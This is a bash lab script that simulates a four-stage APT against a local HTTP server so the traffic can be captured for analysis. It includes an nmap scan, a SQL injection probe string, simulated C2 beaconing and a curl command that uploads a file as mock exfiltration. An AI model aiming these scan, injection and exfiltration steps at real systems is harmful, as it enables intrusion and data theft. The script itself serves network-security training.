#!/usr/bin/env bash
# Experiment 13 - Simulated four-stage APT against a LOCAL target (127.0.0.1:8080).
# Educational lab only. Everything stays on localhost.
#
# Before running:  start a capture and a local target in separate terminals:
#   sudo tcpdump -i any -s 0 -w apt_capture.pcap -v
#   mkdir -p ~/apt_lab/webroot && cd ~/apt_lab/webroot
#   echo "<h1>Lab Target</h1>" > index.php
#   python3 -m http.server 8080 &
set -u
TARGET="127.0.0.1:8080"

echo "[Phase 1] Reconnaissance"
nmap -sS -sV -Pn -p 22,80,443,8080 127.0.0.1

echo "[Phase 2] Initial Access (SQLi probe)"
curl -A "Mozilla/5.0 (APT-Sim)" "http://$TARGET/index.php?id=1%27%20OR%20%271%27=%271"

echo "[Phase 3] C2 beaconing (5s intervals)"
for i in {1..6}; do
    curl -s "http://$TARGET/beacon?host=compromised-01&id=$i" > /dev/null
    sleep 5
done

echo "[Phase 4] Exfiltration + cleanup"
echo "CONFIDENTIAL_LAB_DATA_12345" > /tmp/exfil_test.txt
curl -X POST -F "file=@/tmp/exfil_test.txt" "http://$TARGET/upload"
pkill -f "http.server 8080" || true

echo "[+] Simulation complete. Stop tcpdump (Ctrl+C) and analyse apt_capture.pcap."
